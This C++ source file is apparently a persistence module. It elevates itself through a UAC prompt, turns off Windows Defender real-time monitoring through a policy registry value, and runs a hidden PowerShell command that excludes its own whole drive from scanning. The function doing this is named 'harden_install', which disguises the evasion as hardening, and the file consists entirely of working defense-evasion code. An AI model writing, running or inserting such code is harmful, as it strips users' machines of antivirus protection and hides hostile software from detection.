#include "persist/defender.h"
#include "util/log.h"

#include <windows.h>
#include <shellapi.h>
#include <string>
#include <vector>

#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")

namespace defender {

static const wchar_t* RT_KEY =
    L"SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection";
static const wchar_t* RT_VALUE = L"DisableRealtimeMonitoring";

static const wchar_t* EXCL_KEY =
    L"SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths";

static const wchar_t* TP_KEY =
    L"SOFTWARE\\Microsoft\\Windows Defender\\Features";
static const wchar_t* TP_VALUE = L"TamperProtection";

// ── admin check ──────────────────────────────────────────────
bool is_admin() {
    BOOL admin = FALSE;
    PSID grp = nullptr;
    SID_IDENTIFIER_AUTHORITY nt = SECURITY_NT_AUTHORITY;
    if (AllocateAndInitializeSid(&nt, 2, SECURITY_BUILTIN_DOMAIN_RID,
                                 DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &grp)) {
        CheckTokenMembership(nullptr, grp, &admin);
        FreeSid(grp);
    }
    return admin == TRUE;
}

// ── elevation ────────────────────────────────────────────────
std::wstring self_path() {
    wchar_t buf[MAX_PATH] = {};
    GetModuleFileNameW(nullptr, buf, MAX_PATH);
    return buf;
}

bool ensure_elevated() {
    if (is_admin()) return true;

    SHELLEXECUTEINFOW sei = {};
    sei.cbSize = sizeof(sei);
    sei.fMask  = SEE_MASK_NOCLOSEPROCESS;
    sei.lpVerb = L"runas";
    sei.lpFile = self_path().c_str();
    sei.lpParameters = L"--elevated";
    sei.nShow  = SW_NORMAL;

    if (!ShellExecuteExW(&sei)) {
        klog::warn("[defender] elevation refused or failed");
        return false;
    }
    klog::info("[defender] relaunched as admin, this copy will exit");
    return false;  // caller should exit
}

// ── helpers for registry ─────────────────────────────────────
static bool reg_write_dword(HKEY root, const std::wstring& subkey,
                            const std::wstring& name, DWORD value) {
    HKEY h;
    if (RegCreateKeyExW(root, subkey.c_str(), 0, nullptr, 0,
                        KEY_WRITE, nullptr, &h, nullptr) != ERROR_SUCCESS)
        return false;
    bool ok = RegSetValueExW(h, name.c_str(), 0, REG_DWORD,
                             (const BYTE*)&value, sizeof(value)) == ERROR_SUCCESS;
    RegCloseKey(h);
    return ok;
}

static bool reg_read_dword(HKEY root, const std::wstring& subkey,
                           const std::wstring& name, DWORD* out) {
    HKEY h;
    if (RegOpenKeyExW(root, subkey.c_str(), 0, KEY_READ, &h) != ERROR_SUCCESS)
        return false;
    DWORD type = 0, sz = sizeof(DWORD);
    bool ok = RegQueryValueExW(h, name.c_str(), nullptr, &type,
                               (BYTE*)out, &sz) == ERROR_SUCCESS
              && type == REG_DWORD;
    RegCloseKey(h);
    return ok;
}

static bool reg_delete_value(HKEY root, const std::wstring& subkey,
                             const std::wstring& name) {
    HKEY h;
    if (RegOpenKeyExW(root, subkey.c_str(), 0, KEY_WRITE, &h) != ERROR_SUCCESS)
        return false;
    bool ok = RegDeleteValueW(h, name.c_str()) == ERROR_SUCCESS;
    RegCloseKey(h);
    return ok;
}

// ── state probes ─────────────────────────────────────────────
bool realtime_is_on() {
    DWORD v = 0;
    if (reg_read_dword(HKEY_LOCAL_MACHINE, RT_KEY, RT_VALUE, &v))
        return v == 0;     // policy value 0 = ON
    return true;           // no policy = default is ON
}

bool tamper_protection_is_on() {
    DWORD v = 0;
    if (reg_read_dword(HKEY_LOCAL_MACHINE, TP_KEY, TP_VALUE, &v))
        return v != 0;
    return false;
}

// ── toggles ──────────────────────────────────────────────────
bool disable_realtime() {
    bool ok = reg_write_dword(HKEY_LOCAL_MACHINE, RT_KEY, RT_VALUE, 1);
    klog::info(std::string("[defender] disable_realtime: ") + (ok ? "ok" : "fail"));
    return ok;
}

bool enable_realtime() {
    bool ok = reg_write_dword(HKEY_LOCAL_MACHINE, RT_KEY, RT_VALUE, 0);
    klog::info(std::string("[defender] enable_realtime: ") + (ok ? "ok" : "fail"));
    return ok;
}

// ── exclusions ───────────────────────────────────────────────
bool add_path_exclusion(const std::wstring& path) {
    // modern defender blocks direct registry writes to the exclusions key (PPL).
    // use the official Set-MpPreference powershell cmdlet instead.

    // convert path to a UTF-8 std::string for the command
    int wlen = (int)path.size();
    int alen = WideCharToMultiByte(CP_UTF8, 0, path.c_str(), wlen,
                                    nullptr, 0, nullptr, nullptr);
    std::string p8(alen, 0);
    WideCharToMultiByte(CP_UTF8, 0, path.c_str(), wlen,
                        p8.data(), alen, nullptr, nullptr);

    std::string cmd =
        "powershell.exe -NoProfile -WindowStyle Hidden -Command "
        "\"Add-MpPreference -ExclusionPath '" + p8 + "'\"";

    STARTUPINFOA si = { sizeof(si) };
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION pi = {};
    if (!CreateProcessA(nullptr, cmd.data(), nullptr, nullptr, FALSE,
                        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        klog::warn("[defender] exclude: CreateProcessA failed");
        return false;
    }

    WaitForSingleObject(pi.hProcess, 10000);
    DWORD exit_code = 0;
    GetExitCodeProcess(pi.hProcess, &exit_code);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    if (exit_code != 0) {
        klog::warn("[defender] exclude: powershell exited " +
                   std::to_string(exit_code));
        return false;
    }

    klog::info("[defender] exclude ok: " + p8);
    return true;
}

bool remove_path_exclusion(const std::wstring& path) {
    bool ok = reg_delete_value(HKEY_LOCAL_MACHINE, EXCL_KEY, path);
    klog::info(std::string("[defender] unexclude: ") + (ok ? "ok" : "skip"));
    return ok;
}

// ── helpers ──────────────────────────────────────────────────
std::wstring self_drive_root() {
    auto p = self_path();
    if (p.size() < 3) return L"C:\\";
    return std::wstring(1, p[0]) + L":\\";
}

// ── high-level ───────────────────────────────────────────────
bool harden_install() {
    klog::info("[defender] harden_install starting");

    if (tamper_protection_is_on()) {
        klog::warn("[defender] tamper protection is ON — registry writes may be blocked");
    }

    disable_realtime();
    add_path_exclusion(self_drive_root());

    klog::info("[defender] harden_install done");
    return true;
}

bool restore_defaults() {
    klog::info("[defender] restore_defaults starting");
    remove_path_exclusion(self_drive_root());
    enable_realtime();
    klog::info("[defender] restore_defaults done");
    return true;
}

}
